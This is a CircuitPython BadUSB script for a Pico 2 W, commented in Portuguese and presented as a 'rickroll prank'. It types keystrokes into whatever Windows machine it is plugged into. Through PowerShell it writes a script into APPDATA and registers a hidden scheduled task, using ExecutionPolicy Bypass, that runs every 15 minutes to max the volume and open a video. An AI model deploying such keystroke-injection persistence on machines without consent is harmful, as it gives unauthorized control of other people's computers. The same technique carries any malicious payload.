# Payload Pico 2 W - instala o rickroll prank na maquina conectada
# Requer: pasta adafruit_hid em /lib. Ajustar layout pra pt-br se Windows ABNT2.

import time
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keyboard_layout_us import KeyboardLayoutUS
from adafruit_hid.keycode import Keycode

time.sleep(2)
kbd = Keyboard(usb_hid.devices)
layout = KeyboardLayoutUS(kbd)

# abre o PowerShell pela caixa Executar
kbd.send(Keycode.WINDOWS, Keycode.R)
time.sleep(0.6)
layout.write("powershell\n")
time.sleep(1.5)

# grava o rr.ps1 e registra a tarefa (a cada 15 min) via Register-ScheduledTask
linhas = [
    '$p="$env:APPDATA\\rr.ps1"',
    'Set-Content $p \'if ((Get-Random -Minimum 1 -Maximum 5) -eq 1){$w=New-Object -ComObject WScript.Shell;1..50|%{$w.SendKeys([char]175)};Start-Process "https://www.youtube.com/watch?v=dQw4w9WgXcQ"}\'',
    '$a=New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-WindowStyle Hidden -ExecutionPolicy Bypass -File `"$p`""',
    '$t=New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 15)',
    'Register-ScheduledTask -TaskName "RickRollPrank" -Action $a -Trigger $t -Force',
]
for ln in linhas:
    layout.write(ln)
    kbd.send(Keycode.ENTER)
    time.sleep(0.15)
